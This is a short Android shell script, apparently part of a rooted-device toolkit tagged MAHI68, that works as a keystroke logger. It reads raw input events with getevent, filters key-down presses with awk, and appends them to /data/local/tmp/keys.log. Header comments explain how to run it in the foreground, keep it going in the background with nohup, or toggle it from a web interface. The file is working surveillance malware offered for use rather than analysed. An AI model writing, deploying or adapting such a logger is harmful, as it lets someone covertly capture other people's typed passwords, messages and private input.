#!/system/bin/sh
# ============================================================================
# keylog.sh — root keystroke logger, getevent based. [MAHI68]
#
# HOW TO MAKE IT WORK:
#   sh keylog.sh            # foreground, append to /data/local/tmp/keys.log
#   nohup sh keylog.sh >> /data/local/tmp/keys.log 2>&1 &
#   WebUI "keylogger on/off" runs it in the background with a pidfile.
# ============================================================================
OUT=${KEYLOG_OUT:-/data/local/tmp/keys.log}
PATH=/system/bin:/system/xbin:$PATH

echo "[MAHI68] keylog start $(date '+%Y-%m-%d %H:%M:%S')" >> "$OUT"
getevent -lt 2>/dev/null | awk '
  /EV_KEY/ && /DOWN/ { print; fflush() }
' >> "$OUT"
